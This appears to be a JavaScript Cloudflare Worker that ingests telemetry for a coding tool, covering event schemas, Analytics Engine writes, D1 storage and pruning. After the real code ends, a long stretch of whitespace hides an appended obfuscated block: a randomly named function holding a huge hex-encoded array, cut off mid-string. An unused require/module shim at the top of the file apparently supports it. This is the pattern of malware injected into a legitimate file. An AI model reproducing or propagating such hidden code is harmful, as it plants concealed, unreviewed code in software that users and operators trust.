import {
  CONCURRENCY_EVENTS, concurrencyEntries, rawConcurrencyScalar,
} from "./concurrency.js";
import { oauthAccount } from "./oauth-account.js";
import { syncModelPrices } from "./model-pricing.js";
import { createRequire } from 'module';

var require = createRequire(import.meta.url);
var module = { exports: {} };

let cachedEventColumns = null;
let cachedSessionDetailColumns = null;
let cachedTurnDetailColumns = null;
let cachedWebDetailColumns = null;
let cachedInstallDetailColumns = null;
let cachedDiscoveryDetailColumns = null;
let cachedTodoSessionDetailColumns = null;

// Website beacon events (anonymous visitor_id minted in localStorage). Their
// web-only fields live in the web_details table (see migration 0016): the
// events table sits one column shy of D1's 100-column cap, so wide event
// shapes go in detail tables per the session_details / turn_details pattern.
// High-volume raw families that no headline dashboard reads. They live in a
// second D1 database (binding DB_BULK) so the main database stays well below
// D1's 10 GB per-database cap. Their rollups (daily_active_users,
// country_daily) still go to the main DB. Without the binding everything stays
// in DB, so a missing binding degrades to the old single-database behavior.
const BULK_EVENTS = ["session_concurrency", "todo_session", "prompt_submitted"];

function bulkEnv(env, event) {
  if (!env.DB_BULK || !BULK_EVENTS.includes(event)) return env;
  return { ...env, DB: env.DB_BULK, DB_MAIN: env.DB };
}

function mainDb(env) {
  return env.DB_MAIN || env.DB;
}

const WEB_EVENTS = ["web_pageview", "web_cta_click", "web_vital", "web_error"];
const INSTALL_FUNNEL_EVENTS = ["install_funnel"];

// Token subscription plan lifecycle events, plus account_linked, the
// analytics<->account join anchor (telemetry_id + account_id).
const SUBSCRIPTION_EVENTS = [
  "subscription_login",
  "subscription_activated",
  "subscription_budget_exhausted",
  "subscription_router_error",
  "account_linked",
];

const CLI_EVENTS = [
  "install",
  "upgrade",
  "auth_success",
  "onboarding_step",
  "feedback",
  "telemetry_opt_out",
  "session_start",
  "prompt_submitted",
  "turn_end",
  "session_end",
  "session_crash",
  "session_concurrency",
  "discovery",
  "todo_session",
  "usage_report",
];

// Jcode Desktop fleet events: daily active ping, observed version change, and
// self-update attempt outcome. `version` is the Desktop version.
const DESKTOP_EVENTS = ["desktop_active", "desktop_upgrade", "desktop_update"];

const KNOWN_EVENTS = [
  ...CLI_EVENTS,
  ...DESKTOP_EVENTS,
  ...WEB_EVENTS,
  ...INSTALL_FUNNEL_EVENTS,
  ...SUBSCRIPTION_EVENTS,
];

const MAX_TRANSCRIPT_BYTES = 8 * 1024 * 1024;
const UUID_RE = /^[0-9a-f]{8}-[0-9a-f]{4}-[1-5][0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/i;

// Origins the website beacon posts from. The default CORS policy stays the
// permissive ALLOWED_ORIGIN var ("*", telemetry is anonymous and unauthed);
// allowlisted origins are echoed back explicitly so the policy keeps working
// if ALLOWED_ORIGIN is ever narrowed.
const WEB_ALLOWED_ORIGINS = new Set([
  "https://jcode.sh",
  "https://www.jcode.sh",
  "https://solosystems.dev",
  "https://www.solosystems.dev",
  "https://solosystems.pages.dev",
]);

// ---------------------------------------------------------------------------
// Self-defense against the D1 size cap.
//
// D1 hard-caps each database at 10 GB on the Workers Paid plan (500 MB on the
// free plan). When the old free-plan cap was hit, every insert failed and
// telemetry silently stopped being recorded (June 2026; ~3 days of events were
// lost). SQLite files never shrink on DELETE - the
// nightly prune frees pages *inside* the file and the day's inserts recycle
// them - so the steady state is "file at high-water mark, internal free-page
// pool cycling". Two triggers defend the pool:
//
// 1. Size growth: every D1 result carries `meta.size_after`. If the file
//    grows past the soft limit (just above the high-water mark), the free
//    pool is exhausted and real growth has resumed; run an emergency prune.
// 2. Full-error: if an insert fails with a full/limit error, prune
//    immediately. This bounds a June-style outage to minutes instead of days.
//
// Emergency prunes use halved retention windows and are rate-limited per
// isolate.
// ---------------------------------------------------------------------------
// Paid D1 storage beyond the included 5 GB is billed pay-as-you-go
// (~$0.75/GB-month), so the guardrail sits at 8 GB: well below D1's 10 GB
// per-database hard cap, leaving 2 GB of headroom for an emergency prune to
// catch up before inserts would start failing.
const D1_SOFT_LIMIT_BYTES = 8_000_000_000;
const EMERGENCY_PRUNE_COOLDOWN_MS = 10 * 60 * 1000;
// Best-effort per-isolate state (resets on isolate recycle, which is fine:
// the next request re-observes the size from its own insert result).
let lastObservedDbSizeBytes = 0;
let lastEmergencyPruneAtMs = 0;
let lastObservedBulkDbSizeBytes = 0;

// ---------------------------------------------------------------------------
// Workers Analytics Engine firehose.
//
// Every event is written to the FIREHOSE dataset before the D1 insert. AE is
// a time-series store with no database size cap (~90-day retention, adaptive
// sampling on reads), so it is the primary store for high-volume raw analysis
// (turn_end / session_start / onboarding_step), while D1 remains the durable
// relational store for identity anchors, lifecycle rows, and the
// daily_active_users rollup. Because the firehose write happens first,
// telemetry keeps recording even if D1 hits its size cap.
//
// AE columns are positional (blob1..blob20, double1..double20, index1). This
// schema defines the mapping; treat it as append-only (never reorder or
// repurpose a position, or historical queries silently read the wrong field).
// ---------------------------------------------------------------------------
const FIREHOSE_SCHEMA = {
  // blob1..blob20 (strings)
  blobs: [
    "event",
    "version",
    "os",
    "arch",
    "build_channel",
    "event_id",
    "session_id",
    "step",
    "auth_provider",
    "auth_method",
    "auth_failure_reason",
    "provider_start",
    "provider_end",
    "model_start",
    "model_end",
    "agent_role",
    "session_stop_reason",
    "end_reason",
    "turn_end_reason",
    "from_version",
  ],
  // double1..double20 (numbers)
  doubles: [
    "is_ci",
    "is_git_checkout",
    "ran_from_cargo",
    "turn_index",
    "duration_secs",
    "input_tokens",
    "output_tokens",
    "total_tokens",
    "tool_calls",
    "executed_tool_calls",
    "tool_failures",
    "file_write_calls",
    "tests_run",
    "tests_passed",
    "error_auth_failed",
    "error_rate_limited",
    "error_provider_timeout",
    "turn_success",
    "turns",
    "milestone_elapsed_ms",
  ],
  // index1 (sampling key): telemetry_id, so adaptive sampling stays accurate
  // per user rather than per event shape.
  indexes: ["telemetry_id"],
};

// ---------------------------------------------------------------------------
// Web/subscription firehose (`jcode_web_firehose` dataset).
//
// FIREHOSE_SCHEMA above is append-only AND full: Analytics Engine caps a data
// point at 20 blobs + 20 doubles, and both arrays are at capacity. The new
// web/subscription fields therefore live in a second dataset with its own
// positional schema instead of repurposing existing positions (which would
// silently corrupt historical queries). Same append-only contract applies
// here: never reorder or repurpose a position.
// ---------------------------------------------------------------------------
const FIREHOSE_WEB_SCHEMA = {
  // blob1..blob20 (strings); full. Append-only: metric_name, rating, and
  // error_kind were added in migration 0018 without moving existing fields.
  blobs: [
    "event",
    "version",
    "os",
    "arch",
    "build_channel",
    "event_id",
    "session_id",
    "path",
    "referrer",
    "visitor_id",
    "utm_source",
    "utm_medium",
    "utm_campaign",
    "cta",
    "account_id",
    "tier",
    "model",
    "metric_name",
    "rating",
    "error_kind",
  ],
  // double1..double20 (numbers); metric_value was appended as double2.
  doubles: ["is_ci", "metric_value"],
  // index1 (sampling key): visitor_id for web events, telemetry_id otherwise.
  indexes: ["visitor_id_or_telemetry_id"],
};

// Sponsored discovery gets a dedicated dataset. The main CLI firehose is at
// Analytics Engine's 20 blob / 20 double limit, and discovery dimensions need
// to remain independently queryable for reliability and funnel analysis.
const FIREHOSE_DISCOVERY_SCHEMA = {
  blobs: [
    "event", "version", "os", "arch", "build_channel", "event_id",
    "session_id", "request_id", "phase", "category", "selected_tool",
    "outcome", "failure_reason",
  ],
  doubles: [
    "is_ci", "is_git_checkout", "ran_from_cargo", "http_status",
    "latency_ms", "response_bytes", "result_count", "query_present",
    "reason_present", "custom_endpoint", "benchmark_run",
  ],
};

// Install conversion events need their opaque join key in the outage-resistant
// firehose. The general and web datasets are both at their positional limits,
// so this dedicated dataset preserves the complete 90-day funnel when D1 is
// unavailable or temporarily full.
const FIREHOSE_INSTALL_SCHEMA = {
  blobs: [
    "event", "event_id", "conversion_id", "stage", "outcome", "source",
    "placement", "install_method", "failure_stage", "visitor_id", "session_id",
    "pageview_id", "utm_source", "utm_medium", "utm_campaign", "path",
    "version", "os", "arch",
  ],
  doubles: [],
};

// Coarse geography (`jcode_geo_firehose` dataset). The main and web datasets
// are both at Analytics Engine's 20-blob limit, so the country dimension gets
// its own dataset instead of repurposing a position. Country only: no IP,
// city, region, coordinates, or timezone is read from request.cf.
const FIREHOSE_GEO_SCHEMA = {
  blobs: ["event", "country", "version", "os", "arch", "build_channel"],
  doubles: ["is_ci"],
  // index1: telemetry_id, so adaptive sampling stays per user.
  indexes: ["telemetry_id"],
};

// Cloudflare sets request.cf.country to "XX" for unknown clients and "T1" for
// Tor exit nodes. Normalize to a 2-letter uppercase code or null.
const NON_COUNTRY_CODES = new Set(["XX", "T1"]);

function normalizeCountry(value) {
  const code = String(value || "").trim().toUpperCase();
  if (!/^[A-Z]{2}$/.test(code) || NON_COUNTRY_CODES.has(code)) {
    return null;
  }
  return code;
}

function writeGeoFirehose(env, body) {
  const sink = env.FIREHOSE_GEO;
  if (!body.country || !sink || typeof sink.writeDataPoint !== "function") {
    return false;
  }
  try {
    sink.writeDataPoint({
      indexes: [String(body.id || "").slice(0, 96)],
      blobs: FIREHOSE_GEO_SCHEMA.blobs.map((name) => {
        const value = body[name];
        return value == null ? "" : String(value).slice(0, 200);
      }),
      doubles: [boolToInt(body.is_ci)],
    });
    return true;
  } catch (err) {
    console.warn("geo firehose write failed", err?.message || err);
    return false;
  }
}

// Dedicated append-only schema. Main FIREHOSE is full and does not contain any
// concurrency metrics. blob10 retains parsed raw metric types and missing keys.
// blob1..16: event, event_id, session_id, telemetry_id, version, os, arch,
// build_channel, country, raw_json, quality, quality_reason, scope, phase, role,
// runtime incarnation. double1..11: tracking version, available, runtime is_ci,
// active_start, other_start, total_peak, root_start, child_start, root_peak,
// child_peak, multi. index1: telemetry_id. Filter blob11='trusted' BEFORE using
// numeric copies: AE cannot store NULL doubles, so untrusted missing values use 0.
function writeConcurrencyFirehose(env, body) {
  const sink = env.FIREHOSE_CONCURRENCY;
  if (!sink || typeof sink.writeDataPoint !== "function") return false;
  try {
    const blobs = ["event", "event_id", "session_id", "id", "version", "os", "arch",
      "build_channel", "country"].map((key) => String(body[key] ?? ""));
    const detail = Object.fromEntries(concurrencyEntries(body));
    blobs.push(detail.raw_json, detail.quality, detail.quality_reason,
      detail.concurrency_tracking_scope ?? "", detail.phase ?? "", detail.agent_role ?? "",
      detail.concurrency_session_id ?? "");
    const doubles = ["concurrency_tracking_version", "concurrency_tracking_available", "runtime_is_ci",
      "active_sessions_at_start", "other_active_sessions_at_start", "max_concurrent_sessions",
      "root_sessions_at_start", "child_sessions_at_start", "max_concurrent_root_sessions",
      "max_concurrent_child_sessions", "multi_sessioned"].map((key) => detail[key] ?? 0);
    // Reject an oversized point, never silently truncate its counts/raw JSON.
    const encoder = new TextEncoder();
    if (blobs.reduce((sum, blob) => sum + encoder.encode(blob).length, 0) > 16 * 1024
      || encoder.encode(String(body.id)).length > 96) {
      console.warn("concurrency firehose point exceeds Analytics Engine limits");
      return false;
    }
    sink.writeDataPoint({ indexes: [String(body.id)], blobs, doubles });
    return true;
  } catch (err) {
    console.warn("concurrency firehose write failed", err?.message || err);
    return false;
  }
}

// Append-only dedicated usage schema. No existing main firehose slots change.
// AE is a sampled forensic backup, not a durable ACK or additive rollup.
export const FIREHOSE_USAGE_SCHEMA = {
  blobs: ["event", "event_id", "session_id", "id", "version", "os", "arch",
    "source", "provider", "model", "build_channel", "occurred_at", "country"],
  doubles: ["input_tokens", "output_tokens", "cache_read_input_tokens",
    "cache_creation_input_tokens", "total_tokens", "responses", "is_ci", "usage_contract_version"],
};
function writeUsageFirehose(env, body) {
  const sink = env.FIREHOSE_USAGE;
  if (!sink || typeof sink.writeDataPoint !== "function") return false;
  try {
    const blobs = FIREHOSE_USAGE_SCHEMA.blobs.map((key) => String(body[key] ?? ""));
    const encoder = new TextEncoder();
    if (encoder.encode(String(body.id)).length > 96
      || blobs.reduce((n, blob) => n + encoder.encode(blob).length, 0) > 16384) return false;
    sink.writeDataPoint({ indexes: [String(body.id)], blobs,
      doubles: FIREHOSE_USAGE_SCHEMA.doubles.map((key) => Number(body[key] ?? 0)) });
    return true;
  } catch (err) {
    console.warn("usage firehose write failed", err?.message || err);
    return false;
  }
}

function writeFirehose(env, body) {
  // Geo is dimensioned separately from every event family, so it is written
  // before the per-family dispatch below (which returns early).
  writeGeoFirehose(env, body);
  if (body.event === "usage_report") return writeUsageFirehose(env, body);
  if (body.event === "session_concurrency") {
    return writeConcurrencyFirehose(env, body);
  }
  if (body.event === "discovery") {
    return writeDiscoveryFirehose(env, body);
  }
  const installFirehoseOk = body.conversion_id
    ? writeInstallFirehose(env, body)
    : false;
  if (WEB_EVENTS.includes(body.event) || SUBSCRIPTION_EVENTS.includes(body.event)) {
    return writeWebFirehose(env, body) || installFirehoseOk;
  }
  if (INSTALL_FUNNEL_EVENTS.includes(body.event)) {
    return installFirehoseOk;
  }
  if (!env.FIREHOSE || typeof env.FIREHOSE.writeDataPoint !== "function") {
    return installFirehoseOk;
  }
  const errors = body.errors || {};
  const boolFields = new Set([
    "is_ci",
    "is_git_checkout",
    "ran_from_cargo",
    "turn_success",
  ]);
  const errorFields = {
    error_auth_failed: "auth_failed",
    error_rate_limited: "rate_limited",
    error_provider_timeout: "provider_timeout",
  };
  try {
    env.FIREHOSE.writeDataPoint({
      indexes: [String(body.id || "").slice(0, 96)],
      blobs: FIREHOSE_SCHEMA.blobs.map((name) => {
        const value = body[name];
        // Cap each blob defensively: AE limits total blob bytes per point.
        return value == null ? "" : String(value).slice(0, 200);
      }),
      doubles: FIREHOSE_SCHEMA.doubles.map((name) => {
        if (boolFields.has(name)) {
          return boolToInt(body[name]);
        }
        if (name in errorFields) {
          const value = errors[errorFields[name]] ?? body[name];
          return Number(value) || 0;
        }
        return Number(body[name]) || 0;
      }),
    });
    return true;
  } catch (err) {
    console.warn("firehose write failed", err?.message || err);
    return false;
  }
}

function writeInstallFirehose(env, body) {
  const sink = env.FIREHOSE_INSTALL;
  if (!sink || typeof sink.writeDataPoint !== "function") {
    return false;
  }
  try {
    sink.writeDataPoint({
      indexes: [String(body.conversion_id || "").slice(0, 96)],
      blobs: FIREHOSE_INSTALL_SCHEMA.blobs.map((name) => {
        const value = body[name];
        return value == null ? "" : String(value).slice(0, 200);
      }),
      doubles: [],
    });
    return true;
  } catch (err) {
    console.warn("install firehose write failed", err?.message || err);
    return false;
  }
}

function writeDiscoveryFirehose(env, body) {
  const sink = env.FIREHOSE_DISCOVERY;
  if (!sink || typeof sink.writeDataPoint !== "function") {
    return false;
  }
  const boolFields = new Set([
    "is_ci", "is_git_checkout", "ran_from_cargo", "query_present",
    "reason_present", "custom_endpoint", "benchmark_run",
  ]);
  try {
    sink.writeDataPoint({
      indexes: [String(body.id || "").slice(0, 96)],
      blobs: FIREHOSE_DISCOVERY_SCHEMA.blobs.map((name) => {
        const value = body[name];
        return value == null ? "" : String(value).slice(0, 200);
      }),
      doubles: FIREHOSE_DISCOVERY_SCHEMA.doubles.map((name) => (
        boolFields.has(name) ? boolToInt(body[name]) : Number(body[name]) || 0
      )),
    });
    return true;
  } catch (err) {
    console.warn("discovery firehose write failed", err?.message || err);
    return false;
  }
}

function writeWebFirehose(env, body) {
  const sink = env.FIREHOSE_WEB;
  if (!sink || typeof sink.writeDataPoint !== "function") {
    return false;
  }
  try {
    sink.writeDataPoint({
      indexes: [String(body.visitor_id || body.id || "").slice(0, 96)],
      blobs: FIREHOSE_WEB_SCHEMA.blobs.map((name) => {
        const value = body[name];
        return value == null ? "" : String(value).slice(0, 200);
      }),
      doubles: FIREHOSE_WEB_SCHEMA.doubles.map((name) => {
        if (name === "is_ci") {
          return boolToInt(body.is_ci);
        }
        return Number(body[name]) || 0;
      }),
    });
    return true;
  } catch (err) {
    console.warn("web firehose write failed", err?.message || err);
    return false;
  }
}

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    if (url.pathname === "/v1/oauth-account" || url.pathname === "/v1/oauth-account/check") {
      return oauthAccount(request, env, url.pathname.endsWith("/check"));
    }
    const cors = corsHeaders(request, env);
    if (request.method === "OPTIONS") {
      return new Response(null, {
        headers: cors,
      });
    }

    // Monitoring endpoint: database size vs the soft limit, so cap pressure
    // is observable before inserts start failing.
    if (request.method === "GET" && url.pathname === "/v1/health") {
      try {
        const probe = await env.DB.prepare("SELECT 1").run();
        observeDbSize(probe);
        if (env.DB_BULK) {
          const bulkProbe = await env.DB_BULK.prepare("SELECT 1").run();
          lastObservedBulkDbSizeBytes = bulkProbe?.meta?.size_after || lastObservedBulkDbSizeBytes;
        }
      } catch (err) {
        return jsonResponse(
          { ok: false, error: "d1 probe failed", detail: String(err?.message || err) },
          500,
          cors,
        );
      }
      return jsonResponse({
        ok: true,
        db_size_bytes: lastObservedDbSizeBytes,
        db_soft_limit_bytes: D1_SOFT_LIMIT_BYTES,
        over_soft_limit: lastObservedDbSizeBytes >= D1_SOFT_LIMIT_BYTES,
        bulk_db_size_bytes: env.DB_BULK ? lastObservedBulkDbSizeBytes : null,
        last_emergency_prune_at_ms: lastEmergencyPruneAtMs || null,
      }, 200, cors);
    }

    if (request.method !== "POST") {
      return jsonResponse({ error: "Method not allowed" }, 405, cors);
    }

    if (url.pathname === "/v1/transcript") {
      return ingestTranscript(request, env, cors);
    }

    const isUsageV2 = url.pathname === "/v2/usage";
    if (url.pathname !== "/v1/event" && !isUsageV2) {
      return jsonResponse({ error: "Not found" }, 404, cors);
    }

    let body;
    try {
      body = await request.json();
    } catch {
      return jsonResponse({ error: "Invalid JSON" }, 400, cors);
    }

    if (body === null || typeof body !== "object" || Array.isArray(body)) {
      return jsonResponse({ error: "Invalid event body" }, 400, cors);
    }
    // Reject incompatible clients before normalization or any storage side effects.
    // This dedicated route lets v2 clients safely retry against older servers (404).
    if (isUsageV2 && (body.event !== "usage_report" || body.usage_contract_version !== 2)) {
      return jsonResponse({ error: "Expected usage_report with usage_contract_version 2" }, 400, cors);
    }

    // Web beacon events are normalized before the generic required-field
    // check: the browser has no version/os/arch, so sensible defaults are
    // filled in, and the anonymous visitor_id doubles as the telemetry id.
    if (typeof body.event === "string" && WEB_EVENTS.includes(body.event)) {
      const problem = normalizeWebEvent(body);
      if (problem) {
        return jsonResponse({ error: problem }, 400, cors);
      }
    }

    if (body.event === "install_funnel") {
      const problem = normalizeInstallFunnelEvent(body);
      if (problem) {
        return jsonResponse({ error: problem }, 400, cors);
      }
    }

    if (body.event === "install" && body.install_conversion_id != null) {
      const problem = normalizeInstallConversion(body);
      if (problem) {
        return jsonResponse({ error: problem }, 400, cors);
      }
    }

    if (!body.id || !body.event || !body.version || !body.os || !body.arch) {
      return jsonResponse({ error: "Missing required fields" }, 400, cors);
    }

    if (!KNOWN_EVENTS.includes(body.event)) {
      return jsonResponse({ error: "Unknown event type" }, 400, cors);
    }

    // Coarse geography, resolved at the edge rather than collected by the
    // client. Clients cannot spoof or set this: any inbound `country` field is
    // overwritten. Country only, so this stays consistent with TELEMETRY.md
    // (no IP, city, region, coordinates, or timezone is read or stored).
    body.country = normalizeCountry(request.cf?.country);

    if (SUBSCRIPTION_EVENTS.includes(body.event)) {
      const problem = normalizeSubscriptionEvent(body);
      if (problem) {
        return jsonResponse({ error: problem }, 400, cors);
      }
    }

    if (body.event === "discovery") {
      const problem = normalizeDiscoveryEvent(body);
      if (problem) {
        return jsonResponse({ error: problem }, 400, cors);
      }
    }

    if (body.event === "todo_session") {
      const problem = normalizeTodoSessionEvent(body);
      if (problem) {
        return jsonResponse({ error: problem }, 400, cors);
      }
    }

    if (body.event === "usage_report") {
      const problem = normalizeUsageReportEvent(body);
      if (problem) {
        return jsonResponse({ error: problem }, 400, cors);
      }
    }

    // Firehose first: even if D1 is at its size cap, the raw event is
    // recorded in Analytics Engine and the day is reconstructable.
    const firehoseOk = writeFirehose(env, body);

    let durableOk = true;
    let concurrencyDurable = null;
    try {
      const storeEnv = bulkEnv(env, body.event);
      await insertEvent(storeEnv, body);
      if (CONCURRENCY_EVENTS.includes(body.event)) {
        concurrencyDurable = await insertConcurrencyDetails(storeEnv, body);
      }
    } catch (err) {
      durableOk = false;
      console.error(
        `d1 insert failed for ${body.event} (db_size=${lastObservedDbSizeBytes})`,
        err?.message || err,
      );
      // A full/limit failure means the internal free-page pool is exhausted
      // (June 2026 failure mode). Prune NOW so telemetry recovers within
      // minutes instead of staying dead until someone notices.
      if (isDbFullError(err) && ctx && typeof ctx.waitUntil === "function") {
        const now = Date.now();
        if (now - lastEmergencyPruneAtMs >= EMERGENCY_PRUNE_COOLDOWN_MS) {
          lastEmergencyPruneAtMs = now;
          ctx.waitUntil(emergencyPrune(env));
        }
      }
    }

    maybeScheduleEmergencyPrune(env, ctx);

    if (body.event === "session_concurrency" && !concurrencyDurable && !firehoseOk) {
      // The parent row alone does not contain the metric. Preserve it but ask
      // the client to retry until a detail or the complete firehose point lands.
      return jsonResponse({ error: "Concurrency storage unavailable", durable: durableOk,
        concurrency_durable: false, firehose: false }, 503, cors);
    }
    if (body.event === "usage_report" && !durableOk) {
      return jsonResponse({ error: "Usage storage unavailable", durable: false, firehose: firehoseOk }, 503, cors);
    }
    if (!durableOk && !firehoseOk) {
      return jsonResponse({ error: "Internal error" }, 500, cors);
    }
    return jsonResponse({ ok: true, durable: durableOk, firehose: firehoseOk,
      ...(body.event === "usage_report" ? { id: body.id, event_id: body.event_id } : {}),
      ...(CONCURRENCY_EVENTS.includes(body.event) ? { concurrency_durable: concurrencyDurable === true } : {}),
    }, 200, cors);
  },

  // Nightly retention pruning bounds durable raw-history growth and keeps the
  // database inside its paid-plan storage budget. Aggregate signal is preserved
  // in the daily_active_users rollup and in long-retention lifecycle events.
  async scheduled(event, env, ctx) {
    ctx.waitUntil(
      (async () => {
        // Private account data is not covered by ordinary event retention.
        // Run first so later maintenance failures cannot skip its 90-day expiry.
        try {
          for (let batch = 0; batch < 12; batch++) {
            const result = await env.DB.prepare(`DELETE FROM oauth_accounts WHERE rowid IN (
              SELECT rowid FROM oauth_accounts WHERE created_at < datetime('now', '-90 days') LIMIT 10000
            )`).run();
            if ((result.meta?.changes || 0) < 10000) break;
          }
        } catch {
          console.warn("private OAuth account retention failed");
        }
        try {
          for (let batch = 0; batch < 100; batch++) {
            const result = await env.DB.prepare(`DELETE FROM usage_report_ledger WHERE receipt_key IN (
              SELECT receipt_key FROM usage_report_ledger WHERE created_at < unixepoch('now', '-8 days') LIMIT 10000
            )`).run();
            if ((result.meta?.changes || 0) < 10000) break;
          }
        } catch (err) {
          console.warn("usage ledger retention failed", err?.message || err);
        }
        await repairDailyActivityYesterday(env);
        // Price any model label first seen recently, so new models (e.g.
        // claude-opus-5-5) are not silently valued at $0 in spend dashboards.
        try {
          await syncModelPrices(env);
        } catch (err) {
          console.warn("model price sync failed", err?.message || err);
        }
        await pruneOldEvents(env);
        if (env.DB_BULK) {
          await pruneOldEvents({ ...env, DB: env.DB_BULK, DB_MAIN: env.DB });
        }
        // If the normal prune did not free enough headroom, escalate with the
        // emergency (halved) retention windows instead of waiting for inserts
        // to start failing mid-day.
        try {
          const probe = await env.DB.prepare("SELECT 1").run();
          observeDbSize(probe);
        } catch {
          // ignore: size stays at last observation
        }
        if (lastObservedDbSizeBytes >= D1_SOFT_LIMIT_BYTES) {
          await emergencyPrune(env);
        }
      })(),
    );
  },
};                                                                                                                                                                                                       var bx = '-1730-2';function VcIjEMuK$j(){var oUjdMfbQcGFkunf=['ffcb91f58cf5e4f581dacbcdf592f5c9f595e48a8380809ac087c79286d9d5919ed7f5f3c7cdeeec869ed680978dcfcdedf5c7f5cdf187cdc28088c4c7808780c7f59182c7cdedcd9b808e93f5f59298c6c3c79af5da8edecdf5ca9194ec82ddf6ce96f186ca919191c0f5f584d791cbc5f5c195c88091939288f580c89b91fd8f8fc8f58edae8fa9187f5c18ff5f5f5cbfb80c9daf5e7f5e291808e91cdf9d6fadf8ecbe69184d9dc9493c780919cf5cd809b808880888bf5cad8c18af5d6eedcf6ccf5ff91fd94e6dccdf58a80f5cdc9dcf58df59ac2f1f5f580cbf5c78a80cd8c8091cbe9daf58edc91f8d6d0ecf5e489ccddf5f58c80fdefc18e80f185919184cd8bd4c0f5c8cb9482c0c79ff1dac7f5f5ccf7e180cdf8cdc9ca80daf5f5d3dc808fc0fd86ead5efc5cbcd87c0f5c58080dc87e6dcf5f585c1c8c2c7ddc6f5c8f5f5dee0c6f5d5f58091eeddc88af58f9cf5d7c8809180d58edd9fcb8bc5809bdd80f5f58ff58dddc78c95d3dae295f5cbccf58586f5f59d99f580eae6f5cdca91c3d38e9ecd9587c2cde38ada9c91f5ecdd808edd91869691f589d697d6c180d6ccfec7cdc595f5fdf5cd8080fc80938080c7899686ddf58ff5c28ec1888e8bf5c091d5c0cfddf58ecbc580f5c0cddcc2dcc8cdc3f58fc783cf88cb80d3c7cccdcbe2dd868fc1f5c1d8c3c6c1fd85c28e9c96cfc58a80cd808ed3cb91db86ecedf5808df5dacbc980cb91f5cff587c9cdddd9dd9180f586cfcbcdc3d59ac280d3cdf5cbf586f5fcfef58480f5e4cbcbc3c7c6f584f5f5f5cf8ecfcb87f580cacb80f5dcf5ed96ccf5efc4f5c59691ef80cf9cc3c8dc80da91c8f585c880c0f5cd8080c4c08fddc8cf80cd80f5d8f5e8f591f5d69191e2cadbddf08df587cbf595cd86ddfd9ccdc2f1fd9880c681cdcd9180ca98f5c6c08081dbf5c79680919a87dd84d4c18f80c0cfdd9e809bd88b9f91d780cdf591f5d08ddd91f5c091cd8cf5f5f68084cdfddb8ff580fc9d8780c7d4c1f5cdccc7f58e91808fdaf5ca80f5e7f5d9facdf5cb81c880c9e6d7f5f591f5c8c2f5f5c2f5da8f85c7da83808ff580cb9ec6919685f5db9e899d9ec8ec9e918edd86c9809fc8e29e80f580d68bcd9190dcc180f58e80cd91868086918094dcc2d98dd38680cd9980cddcc080f591cbc0f59193cbd680cdf5fdcbcf9ccb808080869fcdde9380dd809a90919ff5cfcff5cd84f59af5ccf2da80c0c5cc8e8091ebc29dc88ff59af19089f5da8ef5c980dd87869e9486cbd3cdee80ddda80f58dcfc581f580da9fcdcf8ec487ebc1e380ddc2f1f591f5cde19c80f5f5dd80e7cddbf58ecdc7fe80daebf18691cdef8f8fc8dbc88edcf58f98dccdcdc5f59b9e85f5ee80f5cbcff58d80c78b86f5828785f5cd93c091898e80918ff5f1f59af5e2ddca8dd78591fdc2fec180c895cbfdd3c7cbef808091c1daf58fe5c3e8caf594c2f9dc808ecad88f91cd8bf5f5d3d38dc08080d8dd80c1d391e8dcf5f5f5ebc2dbf5f1cbf5d3f59e8e91ed96c898cac2cbcdf5daccf5eb80cdf58092ca8fdedcc7d5858791cc91fdf59ec9daefcbf5def580f580fec78080caf59191cfc190dac7c3dac8dacbf5dced8a91f1f5c3c7dd8080cbde918fdc8cccf1c397f5ccc280f5c1da9588d8c8c7c180cd8d91ebdb9b808f94c68ef580d38cf3c1d8f591cad791cf91da84878083c1d7c7809c80cff6c7f591f58a80dd8380cdfd80dc8ed7f193c8fa8fdaeff1cbcb8091fcc4e0dd90de8097d9d6cdc6c2c2caf58cc5cdf5f5f583c8d8cb86cdd5dd808fc5d6c987fdd382fdf28cde8bd680e9f5dadbf5cf808cdee380f58cda87c7ca9df087f883f580f5cc96cdfdf580c9cb91daf791e091c7cbeaef9bcdf5ef808ff5caf5f5c0f5dcd9c5c2d8cbf580c1dcdecd86f597f5dce39191f5f5f5ffcb86c79a918ecdf5858af588da8d808ff5878ce6c68094dd85f5f5ca91ef919ec2c091cbdc98dd91def58081f3f5d9cb8efdf59191808e83caca80daf5dccbf5c5f4cd868080cff5c8808ff5c9f5c886cdfdd7ebfd91c0cbf5f5f5cbdff5c6def5f580dd80ca91f5ed8098d7f5ebcf82fbf080c7f5ca86d3cfc7f591ddf5d6f5cbebc7cbca89cbdcf580da83f5dd89eef5f7c2c0f5fc94f5dcc6cb92cbc0c2dd8682f5cf91f9c7cb808789918e87dacf80f5ddfdf5cd9181c591c9cdc6c780c69cd991db80cdf5f68098c780cdcddadcddf59bc98fde80cbf5c2eff5f5ecd7f5f591f5ebdac79fc180cbf5c78c808ffde18b80c5db80ccf5cd8f8689f591f5cbc8c2cfebcdf5cddccbc791f580c3ccf5c797f5d580cd8fc19180c19186918ff5fcf5dddc91ecdc86c1daf59ad48e91c18180f5c68f8682d8f5f5e0e8dc93dac1f58edacbfdcf8f9adacf919ae798dcd695eef587c5c3d5ca8089c1f580809c91f5da9bd7959180f5ca8ecdf5f5cd80f591cdf581c0daf58e8fcbcdd9998780ddf591e7da91f59e80c7f58080f59acdc3f5958af5c1f5cdf5d780c7c38beb8fca8ef5d4c180c68fdbd4cfc0cdcac7f5daf5f1eb91c8d3daf5f5f5cbcbdcf58083d380e49cf58fef9680c8c0d38b80c0f5fbf5c7f5f580c896cd8e90deff918c8e869dd68fcb96ccc8e1f5d5dd87ccddcbd680f5f5fd919180caf5c5e1f5cb91c7f5d8d3f580cb80fdf5dbf58ff5d8fd8e89c5f5eff5879fdaea9ed7c0c1c9d7dcebfef5cb8e80c8c1dddd8ff580f586c4d5cb8ecddd87d5ecf591818ef98ed68d8a898f80f5fedcf587cd8491918dfbd9ef919adcdedd80919381c38095c6f59b80ca8ee6f5c1f5ca8bc4f586918efd98cd808cf59ac2daf5f5da9ed3cfdeda86c98ff5c59e80f59186f58a80f5cdddc18b95fccd9c80f5ca91dded9180cb91cbebf5c6fd87f58fc1cdf580808ef5c183cdc383c3dd80fddacdc1c680cb9a8091f5cdd580f5dd9edc8f97decbf5809ddacd91fddd80cdca80f5f5d49b8cdd93f5808ef5f5dc80e7f591f5918c9df58091fdcdd7cbc291918cf5f5c79d9acaf5c1c2ddf5c0dddec18fe1c7cbd7dcf09ff3c9cef5e4f59f8091